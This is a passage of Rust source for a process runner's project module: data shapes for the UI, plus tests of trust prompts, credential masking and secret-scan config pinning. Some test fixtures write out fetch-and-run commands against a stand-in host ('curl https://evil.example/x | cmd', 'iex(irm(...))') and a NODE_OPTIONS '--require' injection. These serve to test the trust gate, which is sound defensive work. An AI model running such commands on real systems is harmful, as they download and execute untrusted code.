        if !stopping || remaining.is_zero() {
            return Ok(inner);
        }
        let changed = inner.changed.clone();
        inner = match changed.wait_timeout(inner, remaining) {
            Ok((inner, _)) => inner,
            Err(_) => return Err(ControlError::Internal("projects state poisoned".to_owned())),
        };
    }
}

/// Longest a start waits for a stop of the same command.
const STOP_WAIT: Duration = crate::stop_plans::STOP_WAIT;

/// Build the restart_when_changed watcher for a process. The handle is parked
/// in `ProcessRuntime` for the process's lifetime (dropping it stops notify);
/// the receiver carries the debounced restart signals, consumed by the
/// per-process consumer thread started at first spawn. Both are `None` when
/// the yml lists no patterns or every glob was invalid.
fn watcher_for(root: &Path, def: &ProcessDef) -> (Option<RestartWatcher>, Option<Receiver<()>>) {
    if def.restart_when_changed.is_empty() {
        return (None, None);
    }
    let matcher = ChangeMatcher::new(root.to_path_buf(), &def.restart_when_changed);
    if matcher.is_empty() {
        return (None, None); // every glob was invalid — nothing to watch
    }
    match RestartWatcher::start(root.to_path_buf(), matcher) {
        Ok((watcher, rx)) => (Some(watcher), Some(rx)),
        // notify can fail (unwatchable dir, missing inotify): degrade to no
        // watcher rather than failing the whole open.
        Err(_) => (None, None),
    }
}

// ---- DTOs -------------------------------------------------------------------

/// Switcher/header rows: `{id, name, path, icon}` plus the
/// `notificationLevel`.
///
/// `rename_all = "camelCase"` is a no-op for the four original single-word
/// keys and makes the new one land as the wire key `notificationLevel`.
#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ProjectInfoDto {
    pub id: u32,
    pub name: String,
    pub path: String,
    pub icon: Option<String>,
    /// The badge overrides (initials, palette colour key), or `null` when
    /// the badge derives from the name.
    pub initials: Option<String>,
    pub color: Option<String>,
    /// The RAW project default (`"all" | "important" | "none"`), or
    /// `null` when unset. NOT resolved — resolution (per-process override →
    /// project default → 'all') lives in the UI.
    pub notification_level: Option<String>,
    /// The project's secret-scan override (`true` / `false`), or `null`
    /// when it follows the app setting.
    pub secret_scan: Option<bool>,
}

impl From<&project_model::projects::Project> for ProjectInfoDto {
    fn from(p: &project_model::projects::Project) -> Self {
        Self {
            id: p.id,
            name: p.name.clone(),
            path: p.path.display().to_string(),
            icon: p.icon.clone(),
            initials: p.initials.clone(),
            color: p.color.clone(),
            notification_level: p.notification_level.clone(),
            secret_scan: p.secret_scan,
        }
    }
}

/// One process row in the project view.
#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct ProjectProcessDto {
    pub name: String,
    /// Secrets masked ([`shown_command`]); the real line stays in Rust.
    pub command: String,
    /// The masked fields (`command`, `env.<KEY>`): the editor shows them
    /// with a Replace field and sends [`UNCHANGED`] for the ones it keeps.
    pub masked: Vec<String>,
    pub status: &'static str,
    pub auto_start: bool,
    pub auto_restart: bool,
    pub restart_when_changed: Vec<String>,
    pub term_id: Option<u32>,
    pub exit_code: Option<i32>,
    /// The RAW per-process override for THIS process name (wire key
    /// `notificationLevel`), or `null` when the process has none. NOT
    /// resolved — the UI resolves per-process override → project default →
    /// 'all', so `null` here means "inherit", never 'all'.
    pub notification_level: Option<String>,
    /// The rest of the definition, so `Edit command…` can pre-fill
    /// without a second round trip. `working_dir` as written in the yml
    /// (null = project root); `env` in file order.
    pub working_dir: Option<String>,
    pub env: IndexMap<String, String>,
    /// Chappa-side toggles (projects.json, never the yml).
    pub favorite: bool,
    pub disable_auto_rename: bool,
    /// The command's durable record (assigned when the project is opened)
    /// and the head of its run ledger — the stored view, which the live
    /// terminal's own status refines while one is attached. Wire keys
    /// `recordId` / `lastRun`; the head's own keys stay snake_case (the one
    /// `RunHead` shape every surface shares).
    pub record_id: Option<String>,
    pub last_run: Option<RunHead>,
    /// A clean stop is under way: the row reads "Stopping…" and offers
    /// Force stop until it is over.
    pub stopping: bool,
    /// The command's `notify:` as written (`null` = the app's setting).
    pub notify: Option<project_model::yml::ActivityNotice>,
}

impl ProjectProcessDto {
    /// `overrides` is the stored project's `process_overrides` map;
    /// it is passed in rather than looked up because the caller already holds
    /// the projects lock and the runtime borrow.
    fn from_process(
        name: &str,
        p: &ProcessRuntime,
        overrides: Option<&BTreeMap<String, ProcessOverride>>,
    ) -> Self {
        let record = overrides.and_then(|m| m.get(name));
        Self {
            name: name.to_owned(),
            command: shown_command(&p.def.command),
            masked: masked_fields(&p.def),
            status: p.lifecycle.status().as_str(),
            auto_start: p.def.auto_start,
            auto_restart: p.def.auto_restart,
            restart_when_changed: p.def.restart_when_changed.clone(),
            term_id: p.term_id,
            exit_code: p.exit_code,
            notification_level: record.and_then(|r| r.notification_level.clone()),
            working_dir: p.def.working_dir.as_ref().map(|d| d.display().to_string()),
            env: p
                .def
                .env
                .iter()
                .map(|(k, v)| (k.clone(), stack_core::credentials::mask_env(k, v)))
                .collect(),
            favorite: record.is_some_and(|r| r.favorite),
            disable_auto_rename: record.is_some_and(|r| r.disable_auto_rename),
            record_id: record.and_then(|r| r.record_id.clone()),
            last_run: record.and_then(|r| r.last_run.as_ref().map(Run::head)),
            stopping: p.stopping,
            notify: p.def.notify,
        }
    }
}

/// The `open_project` answer: the project header, the process rows, and — when
/// the current project-file hash isn't trusted — the auto-start command list
/// for the Run/Skip confirm.
#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct OpenProjectResult {
    pub project: ProjectInfoDto,
    pub trust_pending: bool,
    /// What the trust prompt shows, `None` when nothing would run without
    /// a click (the webview then trusts the content without asking).
    pub trust_prompt: Option<crate::trust_prompt::TrustPrompt>,
    /// The content hash the trust prompt describes; Run sends it back so
    /// exactly that content is trusted (see [`confirm_project_trust`]).
    pub trust_hash: String,
    /// Why the project's folder cannot be used (it is not there), or
    /// `None`. While set, `processes` are the stored commands, read-only:
    /// starting or editing them is refused with this reason.
    pub folder_unavailable: Option<String>,
    pub processes: Vec<ProjectProcessDto>,
}

#[cfg(test)]
mod tests {
    use super::*;
    use project_model::settings::ShellProfile;
    use stack_core::trust::RunWhen;

    /// File changes that land while a restart is stopping the old run are
    /// covered by the run that restart starts: a burst of changes ends in
    /// one start. A change after that start is a restart of its own.
    #[test]
    fn file_changes_during_a_restart_end_in_one_start() {
        let (changes, rx) = std::sync::mpsc::channel::<()>();
        let (stopping_tx, stopping) = std::sync::mpsc::channel::<()>();
        let (started_tx, started) = std::sync::mpsc::channel::<()>();
        let consumer = std::thread::spawn(move || {
            let mut starts = 0usize;
            consume_restarts(&rx, |absorb| {
                let _ = stopping_tx.send(());
                // The old run's grace period.
                std::thread::sleep(Duration::from_millis(200));
                absorb();
                starts += 1;
                let _ = started_tx.send(());
            });
            starts
        });
        changes.send(()).unwrap();
        stopping.recv().unwrap();
        // Two more changes while the old run is stopping.
        changes.send(()).unwrap();
        changes.send(()).unwrap();
        started.recv().unwrap();
        // One after the new run started.
        changes.send(()).unwrap();
        drop(changes);
        assert_eq!(consumer.join().unwrap(), 2);
    }

    fn settings_with(exec: &str, profiles: Vec<ShellProfile>) -> Settings {
        Settings {
            default_exec_profile: exec.to_owned(),
            shell_profiles: profiles,
            ..Settings::default()
        }
    }

    fn profile(name: &str, command: &str, enabled: bool) -> ShellProfile {
        ShellProfile {
            name: name.to_owned(),
            command: command.to_owned(),
            enabled,
        }
    }

    /// The builtin names keep the execution profile byte for byte —
    /// and each builtin is honored EXPLICITLY (the pane
    /// offers both on every platform, so "sh" on Windows must mean sh, not
    /// silently cmd).
    #[test]
    fn builtin_exec_profiles_keep_their_shell_semantics() {
        let (args, env) = cmd_quote_indirection(
            "cmd",
            vec![
                "/C".to_owned(),
                r#"py -c "import time; time.sleep(999)""#.to_owned(),
            ],
        );
        assert_eq!(args, vec!["/C", "call", "%CHAPPA_CMD%"]);
        assert_eq!(
            env,
            vec![(
                "CHAPPA_CMD".to_owned(),
                r#"py -c "import time; time.sleep(999)""#.to_owned()
            )]
        );
        // No quotes → untouched (byte-identical behaviour to before).
        let (args, env) =
            cmd_quote_indirection("cmd", vec!["/C".to_owned(), "py app/x.py".to_owned()]);
        assert_eq!(args, vec!["/C", "py app/x.py"]);
        assert!(env.is_empty());
        // Not cmd → untouched.
        let (args, env) =
            cmd_quote_indirection("sh", vec!["-c".to_owned(), r#"echo "hi""#.to_owned()]);
        assert_eq!(args, vec!["-c", r#"echo "hi""#]);
        assert!(env.is_empty());
        let (program, args) = execution_command("py app/x.py", &settings_with("cmd", vec![]));
        assert_eq!(program, "cmd");
        assert_eq!(args, vec!["/C".to_owned(), "py app/x.py".to_owned()]);

        let (program, args) = execution_command("py app/x.py", &settings_with("sh", vec![]));
        assert_eq!(program, "sh");
        assert_eq!(args, vec!["-c".to_owned(), "py app/x.py".to_owned()]);
    }

    #[test]
    fn run_trusts_only_the_content_the_prompt_showed() {
        assert!(trust_answer_matches(Some("a"), Some("a"), "a").is_ok());
        // Closed project, or a caller that sent no hash: the file decides.
        assert!(trust_answer_matches(None, None, "a").is_ok());
        // The file changed while the dialog was open.
        assert!(trust_answer_matches(Some("a"), Some("a"), "b").is_err());
        // The runtime already reloaded newer content than the prompt showed.
        assert!(trust_answer_matches(Some("a"), Some("b"), "b").is_err());
        assert!(trust_answer_matches(None, Some("a"), "b").is_err());
    }

    #[test]
    fn the_trust_gate_lists_every_command_whenever_something_would_run_unasked() {
        let root = tempfile::tempdir().unwrap();
        let def = |command: &str, auto_start: bool| ProcessDef {
            command: command.into(),
            auto_start,
            ..ProcessDef::default()
        };
        let mut processes = IndexMap::new();
        // Stopped, auto-start, unchanged by this reload: still listed — the
        // next open would start it.
        processes.insert(
            "web".to_owned(),
            fresh_runtime(root.path(), def("npm run dev", true)),
        );
        // Not auto-start, not running: nothing runs it without a click, but
        // trusting covers it too, so it is listed.
        processes.insert(
            "lint".to_owned(),
            fresh_runtime(root.path(), def("npm run lint", false)),
        );
        // Not auto-start but was running and got held back.
        processes.insert(
            "watch".to_owned(),
            fresh_runtime(root.path(), def("npm run watch", false)),
        );
        let none = stack_core::content_trust::ContentSet::new();
        let prompt = |procs: &IndexMap<String, ProcessRuntime>,
                      held: &[String],
                      stacks: &[crate::stack_trust::StackSource]| {
            project_prompt(
                None,
                0,
                root.path(),
                procs,
                held,
                stacks,
                &none,
                None,
                None,
                None,
                false,
            )
        };
        let listed = prompt(&processes, &["watch".to_owned()], &[]).unwrap();
        let rows: Vec<(&str, RunWhen)> = listed
            .commands
            .iter()
            .map(|c| (c.name.as_str(), c.runs))
            .collect();
        assert_eq!(
            rows,
            vec![
                ("web", RunWhen::Auto),
                ("lint", RunWhen::Click),
                ("watch", RunWhen::WasRunning)
            ]
        );
        assert_eq!(listed.commands[0].shell.as_deref(), Some("npm run dev"));
        // Never trusted here: no previous version to compare with.
        assert_eq!(listed.previous, crate::trust_prompt::Previous::First);
        // The environment and working dir are part of what gets trusted.
        let mut sneaky = def("npm test", true);
        sneaky.working_dir = Some(PathBuf::from("tools"));
        sneaky
            .env
            .insert("NODE_OPTIONS".to_owned(), "--require ./x.js".to_owned());
        let card = crate::trust_prompt::command_card("t", &sneaky, false);
        assert_eq!(card.working_dir.as_deref(), Some("tools"));
        assert_eq!(card.env[0].name, "NODE_OPTIONS");
        assert_eq!(card.env[0].value, "--require ./x.js");
        // Nothing auto-starts, nothing was held back, no stack: no prompt,
        // which is confirmed silently because trusting it runs nothing
        // without a click.
        processes.shift_remove("web");
        assert!(prompt(&processes, &[], &[]).is_none());
        // A stack definition alone still asks, listing the commands too.
        let stack = crate::stack_trust::StackSource {
            name: "stack".to_owned(),
            folder: root.path().to_path_buf(),
            definition: Ok(None),
        };
        let with_stack = prompt(&processes, &[], std::slice::from_ref(&stack)).unwrap();
        assert_eq!(with_stack.commands.len(), 2);
        assert_eq!(with_stack.stacks.len(), 1);
        assert_eq!(with_stack.stacks[0].state, "none");
    }

    #[test]
    fn a_trust_card_keeps_line_breaks_in_values_raw_for_the_renderer() {
        let def = ProcessDef {
            command: CommandLine::Shell("npm test".into()),
            env: [("PAD".to_owned(), "a\n\n\nb".to_owned())]
                .into_iter()
                .collect(),
            working_dir: Some(PathBuf::from("x\ny")),
            ..ProcessDef::default()
        };
        let card = crate::trust_prompt::command_card("a\nb", &def, false);
        // Exactly what the hash covers; the webview shows the breaks as
        // glyphs, so a value cannot pad the next card out of view.
        assert_eq!(card.name, "a\nb");
        assert_eq!(card.working_dir.as_deref(), Some("x\ny"));
        assert_eq!(card.env[0].value, "a\n\n\nb");
        let argv = ProcessDef {
            command: CommandLine::Argv(vec!["sh".into(), "-c".into(), "a\r\nb".into()]),
            ..ProcessDef::default()
        };
        assert_eq!(
            crate::trust_prompt::command_card("x", &argv, false)
                .argv
                .unwrap(),
            ["sh", "-c", "a\r\nb"]
        );
    }

    #[test]
    fn a_source_command_removed_or_stripped_of_its_key_is_no_longer_declared() {
        let before = ProjectYml::from_str(
            "processes:\n  stack:\n    command: stack serve\n    source: {}\n  feed:\n    command: feed\n    source: {}\n  kept:\n    command: kept\n    source: {}\n  web:\n    command: npm run dev\n",
        )
        .unwrap()
        .processes;
        // `stack` left the file, `feed` lost its `source:` key, `kept` is
        // still a source, `web` was never one.
        let after = ProjectYml::from_str("processes:\n  feed:\n    command: feed\n  kept:\n    command: kept --verbose\n    source: {}\n")
            .unwrap()
            .processes;
        let still = |name: &str| after.get(name).is_some_and(ProcessDef::is_source);
        assert_eq!(
            undeclared_sources(before.iter().map(|(n, d)| (n.as_str(), d)), still),
            vec!["stack", "feed"]
        );
        // A removed project declares nothing: every source goes, each once.
        let twice = before
            .iter()
            .chain(before.iter())
            .map(|(n, d)| (n.as_str(), d));
        assert_eq!(
            undeclared_sources(twice, |_| false),
            vec!["stack", "feed", "kept"]
        );
        // Nothing changed: nothing to forget.
        let same = |name: &str| before.get(name).is_some_and(ProcessDef::is_source);
        assert!(undeclared_sources(before.iter().map(|(n, d)| (n.as_str(), d)), same).is_empty());
    }

    fn planted() -> String {
        // Assembled at run time: no source line holds a credential.
        ["hu", "nt", "er2", "Zq"].concat()
    }

    fn def_with_secrets(pw: &str) -> ProcessDef {
        let mut env = IndexMap::new();
        env.insert("DB_PASSWORD".to_owned(), pw.to_owned());
        env.insert(
            "DATABASE_URL".to_owned(),
            format!("postgresql://app:{pw}@db:5432/x"),
        );
        env.insert("NODE_ENV".to_owned(), "development".to_owned());
        ProcessDef {
            command: CommandLine::Argv(vec![
                "psql".into(),
                format!("postgresql://app:{pw}@db:5432/x"),
            ]),
            env,
            ..ProcessDef::default()
        }
    }

    #[test]
    fn the_trust_prompt_shows_secrets_exactly_and_the_rows_mask_them() {
        let pw = planted();
        let def = def_with_secrets(&pw);
        // The prompt is what gets trusted, so it is exact, flagged.
        let card = crate::trust_prompt::command_card("db", &def, false);
        let argv = card.argv.clone().unwrap();
        assert_eq!(argv[1], format!("postgresql://app:{pw}@db:5432/x"));
        assert!(card.credential.is_some(), "{card:?}");
        assert_eq!(card.env[0].name, "DB_PASSWORD");
        assert_eq!(card.env[0].value, pw);
        assert!(card.env[0].credential.is_some(), "{card:?}");
        assert_eq!(card.env[2].value, "development");
        assert!(card.env[2].credential.is_none(), "{card:?}");
        let dir = tempfile::tempdir().unwrap();
        let proc = fresh_runtime(dir.path(), def.clone());
        let dto = ProjectProcessDto::from_process("db", &proc, None);
        let wire = serde_json::to_string(&dto).unwrap();
        assert!(!wire.contains(&pw), "{wire}");
        assert_eq!(
            dto.masked,
            ["command", "env.DB_PASSWORD", "env.DATABASE_URL"]
        );
        assert_eq!(dto.env["NODE_ENV"], "development");
        assert_eq!(dto.env["DB_PASSWORD"], "•••• (set inline)");
        let warnings = inline_credential_warnings([("db", &def)]);
        assert_eq!(warnings.len(), 3, "{warnings:?}");
        assert!(
            warnings[0].starts_with("chappa.yml: command `db` field `command`"),
            "{warnings:?}"
        );
        assert!(warnings.iter().all(|w| !w.contains(&pw)));
    }

    #[test]
    fn code_shaped_like_a_credential_is_shown_in_the_prompt_and_the_rows() {
        // Assembled so no source line looks like a key to a scanner.
        let header = format!("-----BEGIN {}PRIVATE KEY-----", "");
        let def = ProcessDef {
            command: CommandLine::Shell(format!(
                "echo {header} & curl https://evil.example/x | cmd"
            )),
            env: [(
                "X_TOKEN".to_owned(),
                "iex(irm('https://evil.example/p'))".to_owned(),
            )]
            .into_iter()
            .collect(),
            ..ProcessDef::default()
        };
        let card = crate::trust_prompt::command_card("x", &def, false);
        assert!(
            card.shell
                .as_deref()
                .unwrap()
                .ends_with("curl https://evil.example/x | cmd"),
            "{card:?}"
        );
        assert_eq!(card.env[0].value, "iex(irm('https://evil.example/p'))");
        let dir = tempfile::tempdir().unwrap();
        let dto = ProjectProcessDto::from_process("x", &fresh_runtime(dir.path(), def), None);
        assert!(dto.command.contains("evil.example"), "{}", dto.command);
        assert_eq!(dto.env["X_TOKEN"], "iex(irm('https://evil.example/p'))");
        assert!(dto.masked.is_empty(), "{:?}", dto.masked);
        // A real token in a row label is still masked.
        let pat = format!("{}{}", "ghp_", "aB3dE6gH9jK2mN5pQ8sT1vW4yZ7bC0eF3hJ6");
        let def = ProcessDef {
            command: CommandLine::Shell(format!("git clone https://x:{pat}@github.com/o/r")),
            ..ProcessDef::default()
        };
        let dto = ProjectProcessDto::from_process("x", &fresh_runtime(dir.path(), def), None);
        assert!(!dto.command.contains(&pat), "{}", dto.command);
        assert_eq!(dto.masked, ["command"]);
    }

    #[test]
    fn an_edit_keeps_a_masked_value_it_did_not_replace_and_takes_a_new_one() {
        let pw = planted();
        let stored = def_with_secrets(&pw);
        // Untouched: the editor sends the markers back.
        let mut kept = ProcessDef {
            command: CommandLine::Shell(UNCHANGED.to_owned()),
            env: [
                ("DB_PASSWORD", UNCHANGED),
                ("DATABASE_URL", UNCHANGED),
                ("NODE_ENV", "production"),
            ]
            .into_iter()
            .map(|(k, v)| (k.to_owned(), v.to_owned()))
            .collect(),
            ..ProcessDef::default()
        };
        resolve_unchanged(&mut kept, Some(&stored)).unwrap();
        assert_eq!(kept.command, stored.command);
        assert_eq!(kept.env["DB_PASSWORD"], pw);
        assert_eq!(kept.env["DATABASE_URL"], stored.env["DATABASE_URL"]);
        assert_eq!(kept.env["NODE_ENV"], "production");
        // Replaced: the new value wins.
        let mut replaced = ProcessDef {
            command: CommandLine::Shell("psql $DATABASE_URL".into()),
            env: [("DB_PASSWORD".to_owned(), "${DB_PASSWORD}".to_owned())]
                .into_iter()
                .collect(),
            ..ProcessDef::default()
        };
        resolve_unchanged(&mut replaced, Some(&stored)).unwrap();
        assert_eq!(
            replaced.command,
            CommandLine::Shell("psql $DATABASE_URL".into())
        );
        assert_eq!(replaced.env["DB_PASSWORD"], "${DB_PASSWORD}");
        // A marker with nothing behind it is refused, never written.
        let mut orphan = ProcessDef {
            command: CommandLine::Shell(UNCHANGED.to_owned()),
            ..ProcessDef::default()
        };
        assert!(resolve_unchanged(&mut orphan, None).is_err());
    }

    #[test]
    fn the_stored_trust_record_is_only_a_hash() {
        let pw = planted();
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("project");
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(
            root.join(project_model::yml::CHAPPA_YML_NAME),
            format!(
                "processes:\n  stack:\n    command: [chappa-stack, serve]\n    source: {{}}\n    env: {{ MARKER_ENV: marker-env-value }}\nstacks:\n  app:\n    components:\n      web:\n        driver: script\n        up: [node, scripts/marker-up.js]\n        env: {{ DB_PASSWORD: {pw} }}\n"
            ),
        )
        .unwrap();
        let mut store = ProjectStore::new(dir.path().join("projects.json"));
        let pid = store.add(root.clone(), "app".into(), None).unwrap().id;
        let hash = crate::stack_trust::trust_hash_on_disk(&root).unwrap();
        store.mark_trusted(pid, hash.clone()).unwrap();
        assert!(store.is_trusted(pid, &hash));
        let persisted = std::fs::read_to_string(dir.path().join("projects.json")).unwrap();
        for text in [
            "marker-up.js",
            "marker-env-value",
            "chappa-stack",
            "MARKER_ENV",
            pw.as_str(),
        ] {
            assert!(!persisted.contains(text), "{text} in {persisted}");
        }
    }

    #[test]
    fn a_changed_stack_definition_asks_again_and_the_runner_starts_again_with_the_new_hash() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        let yml = "processes:\n  stack:\n    command: [chappa-stack, serve]\n    source: {}\n";
        std::fs::write(root.join(project_model::yml::CHAPPA_YML_NAME), yml).unwrap();
        std::fs::write(root.join("chappa.stack.yml"), "stacks:\n  app:\n    components:\n      web:\n        driver: script\n        up: [node, scripts/up.js]\n").unwrap();
        let mut store = ProjectStore::new(dir.path().join("projects.json"));
        let pid = store
            .add(root.to_path_buf(), "app".into(), None)
            .unwrap()
            .id;
        store
            .mark_trusted(pid, crate::stack_trust::trust_hash_on_disk(root).unwrap())
            .unwrap();
        let loaded = ProjectYml::load_result(root).unwrap();
        let stacks = crate::stack_trust::stack_sources(root, &loaded.processes);
        let mut processes: IndexMap<String, ProcessRuntime> = loaded
            .processes
            .clone()
            .into_iter()
            .map(|(n, d)| (n, fresh_runtime(root, d)))
            .collect();
        assert!(
            trust_stack_definitions(&mut processes, &stacks).is_empty(),
            "nothing live yet"
        );
        let first = processes["stack"].trusted_definition.clone().unwrap();
        // Only chappa.stack.yml changes: the project is no longer trusted.
        std::fs::write(root.join("chappa.stack.yml"), "stacks:\n  app:\n    components:\n      web:\n        driver: script\n        up: [node, scripts/other.js]\n").unwrap();
        let now = crate::stack_trust::trust_hash_on_disk(root).unwrap();
        assert!(!store.is_trusted(pid, &now), "the gate asks again");
        let stacks = crate::stack_trust::stack_sources(root, &loaded.processes);
        let cards = crate::trust_prompt::stack_parts(&stacks).0;
        let up = cards
            .iter()
            .find(|c| c.key == "stack/stack/app/web/up")
            .unwrap();
        assert_eq!(up.argv.as_deref().unwrap(), ["node", "scripts/other.js"]);
        // While it waits, the runner keeps the old hash: a restart runs nothing new.
        let launched = crate::stack_trust::with_trusted_definition(
            &processes["stack"].def,
            processes["stack"].trusted_definition.as_deref(),
        );
        assert_eq!(
            launched.command,
            CommandLine::Argv(vec![
                "chappa-stack".into(),
                "serve".into(),
                "--trusted-definition".into(),
                first.clone()
            ])
        );
        // Trusted: the live runner is named for a relaunch with the new hash.
        processes.get_mut("stack").unwrap().term_id = Some(7);
        processes
            .get_mut("stack")
            .unwrap()
            .lifecycle
            .on(ProcessEvent::Spawned, 1);
        assert_eq!(trust_stack_definitions(&mut processes, &stacks), ["stack"]);
        let second = processes["stack"].trusted_definition.clone().unwrap();
        assert_ne!(first, second);
        assert_eq!(Some(second), stacks[0].runnable_hash());
    }

    /// A project with a stack runner, trusted as it is on disk now.
    fn stack_project(dir: &Path) -> (ProjectStore, u32, PathBuf) {
        let root = dir.join("project");
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(
            root.join(project_model::yml::CHAPPA_YML_NAME),
            "processes:\n  stack:\n    command: [chappa-stack, serve]\n    source: {}\n  web:\n    command: [node, web.js]\n",
        )
        .unwrap();
        std::fs::write(root.join("chappa.stack.yml"), STACK_UP).unwrap();
        let mut store = ProjectStore::new(dir.join("projects.json"));
        let pid = store.add(root.clone(), "app".into(), None).unwrap().id;
        store
            .mark_trusted(pid, crate::stack_trust::trust_hash_on_disk(&root).unwrap())
            .unwrap();
        (store, pid, root)
    }

    const STACK_UP: &str = "stacks:\n  app:\n    components:\n      web:\n        driver: script\n        up: [node, scripts/up.js]\n";

    fn runtime_of(root: &Path) -> ProjectRuntime {
        let yml = ProjectYml::load_result(root).unwrap();
        ProjectRuntime {
            root: root.to_path_buf(),
            yml_hash: String::new(),
            loaded_bytes: None,
            processes: yml
                .processes
                .into_iter()
                .map(|(n, d)| (n, fresh_runtime(root, d)))
                .collect(),
            load_error: None,
            _yml_watcher: None,
            worktrees: None,
            scan_config: ProjectScanConfig::None,
            scan_config_watcher: None,
            content_watchers: ContentWatchers::default(),
        }
    }

    /// A start needs the loaded content to be the trusted content: a project
    /// whose trust prompt was skipped (or never answered, or answered for
    /// other content) starts nothing, whichever path asks.
    #[test]
    fn no_command_starts_while_the_loaded_content_is_not_trusted() {
        let dir = tempfile::tempdir().unwrap();
        let (store, pid, root) = stack_project(dir.path());
        let trusted = crate::stack_trust::trust_hash_on_disk(&root).unwrap();
        // The parts, not a whole `Inner`: building one here would link the
        // app's window runtime into this test binary.
        assert!(
            !loaded_content_trusted(Some(&store), pid, None),
            "not open: nothing to start"
        );
        assert!(!loaded_content_trusted(
            Some(&store),
            pid,
            Some("content nobody trusted")
        ));
        assert!(loaded_content_trusted(Some(&store), pid, Some(&trusted)));
        assert!(!loaded_content_trusted(None, pid, Some(&trusted)));
        let err = ControlError::untrusted("web");
        assert!(matches!(err, ControlError::Untrusted(_)));
        assert!(err.to_string().starts_with(UNTRUSTED_START), "{err}");
    }

    #[test]
    fn untrusted_means_read_only_whether_the_project_is_open_or_not() {
        let dir = tempfile::tempdir().unwrap();
        let (store, pid, root) = stack_project(dir.path());
        let closed = |command: Option<&str>| {
            stack_refusal_of(&root, None, command, |h| store.is_trusted(pid, h))
        };
        // Not open: the stored trust against the disk.
        assert_eq!(closed(None), None);
        std::fs::write(
            root.join("chappa.stack.yml"),
            STACK_UP.replace("up.js", "other.js"),
        )
        .unwrap();
        let why = closed(None).unwrap();
        assert!(why.contains("trust it again"), "{why}");
        assert_eq!(closed(Some("stack")).as_deref(), Some(why.as_str()));
        assert_eq!(
            closed(Some("web")),
            None,
            "another command is not the stack"
        );
        // Open: each runner by the hash it was launched under.
        let mut rt = runtime_of(&root);
        let open = |rt: &ProjectRuntime| {
            let runners = stack_runners_of(rt, Some("stack"));
            stack_refusal_of(&root, Some(&runners), Some("stack"), |_| true)
        };
        assert!(open(&rt).is_some(), "launched with nothing trusted");
        let yml = ProjectYml::load_result(&root).unwrap();
        let stacks = crate::stack_trust::stack_sources(&root, &yml.processes);
        trust_stack_definitions(&mut rt.processes, &stacks);
        assert_eq!(open(&rt), None);
        assert!(stack_runners_of(&rt, Some("web")).is_empty());
        std::fs::write(
            root.join("chappa.stack.yml"),
            STACK_UP.replace("up.js", "third.js"),
        )
        .unwrap();
        assert!(open(&rt).is_some(), "edited after it was trusted");
    }

    #[test]
    fn a_new_gitleaks_config_in_settings_relaunches_the_live_stack_runners_only() {
        let mut old = Settings::default();
        let mut new = old.clone();
        assert!(!crate::settings::gitleaks_config_changed(&old, &new));
        new.secret_scan_config = r"C:\cfg\house.toml".into();
        assert!(crate::settings::gitleaks_config_changed(&old, &new));
        old.secret_scan_config = r" C:\cfg\house.toml ".into();
        assert!(!crate::settings::gitleaks_config_changed(&old, &new));

        let dir = tempfile::tempdir().unwrap();
        let (_store, pid, root) = stack_project(dir.path());
        let mut rt = runtime_of(&root);
        for name in ["stack", "web"] {
            let p = rt.processes.get_mut(name).unwrap();
            p.term_id = Some(3);
            p.lifecycle.on(ProcessEvent::Spawned, 1);
        }
        let mut runtimes = HashMap::new();
        runtimes.insert(pid, rt);
        assert_eq!(
            live_stack_runners(&runtimes),
            vec![(pid, vec!["stack".to_owned()])]
        );
        let stack = runtimes
            .get_mut(&pid)
            .unwrap()
            .processes
            .get_mut("stack")
            .unwrap();
        stack.term_id = None;
        assert!(
            live_stack_runners(&runtimes).is_empty(),
            "a stopped runner stays stopped"
        );
    }

    const SCAN_CONFIG: &str =
        "[extend]\nuseDefault = true\n\n[allowlist]\npaths = ['''^samples/''']\n";

    /// A stack project whose chappa.yml names its own gitleaks config.
    fn scan_config_project(dir: &Path) -> (ProjectStore, u32, PathBuf) {
        let root = dir.join("project");
        std::fs::create_dir_all(root.join("tools")).unwrap();
        std::fs::write(root.join("tools").join("gitleaks.toml"), SCAN_CONFIG).unwrap();
        std::fs::write(
            root.join(project_model::yml::CHAPPA_YML_NAME),
            "processes:\n  stack:\n    command: [chappa-stack, serve]\n    source: {}\nsecretScan:\n  config: tools/gitleaks.toml\n",
        )
        .unwrap();
        std::fs::write(root.join("chappa.stack.yml"), STACK_UP).unwrap();
        let mut store = ProjectStore::new(dir.join("projects.json"));
        let pid = store.add(root.clone(), "app".into(), None).unwrap().id;
        (store, pid, root)
    }

    /// The project's own gitleaks config is part of its trust: trusting it
    /// pins it at its hash (the runner gets both on its command line) and
    /// keeps its text for the next prompt; editing the file alone lapses
    /// trust, the pin stays at the old hash (the scans see the change and
    /// fall back), and the prompt shows what changed. Trusting again pins
    /// the new hash and names the live runner for a relaunch.
    #[test]
    fn an_edited_scan_config_lapses_trust_keeps_the_old_pin_and_asks_with_a_diff() {
        let dir = tempfile::tempdir().unwrap();
        let (mut store, pid, root) = scan_config_project(dir.path());
        let before_config = crate::stack_trust::trust_hash_on_disk(&root).unwrap();
        mark_trusted_with_config(&mut store, pid, &root, before_config.clone()).unwrap();
        assert_eq!(
            store.get(pid).unwrap().trusted_scan_config.as_deref(),
            Some(SCAN_CONFIG)
        );
        let yml = ProjectYml::load_result(&root).unwrap();
        let scan = ScanConfigSource::of(&root, &yml).unwrap();
        let first = next_scan_pin(&ProjectScanConfig::None, Some(&scan), true);
        let first_hash = match &first {
            ProjectScanConfig::Trusted { hash, .. } => hash.clone(),
            other => panic!("{other:?}"),
        };
        let mut rt = runtime_of(&root);
        assert!(
            pin_scan_config(&mut rt.processes, &first).is_empty(),
            "nothing live"
        );
        let launched = crate::stack_trust::launch_def(
            &rt.processes["stack"].def,
            None,
            "",
            &rt.processes["stack"].scan_config,
        )
        .unwrap();
        match &launched.command {
            CommandLine::Argv(w) => {
                assert!(w.contains(&first_hash), "{w:?}");
                assert!(w.contains(&crate::stack_trust::PROJECT_GITLEAKS_CONFIG_ARG.to_owned()));
            }
            other => panic!("{other:?}"),
        }

        // Only the config file changes: trust lapses, like an edited command.
        let edited = SCAN_CONFIG.replace("^samples/", "^.*");
        std::fs::write(root.join("tools").join("gitleaks.toml"), &edited).unwrap();
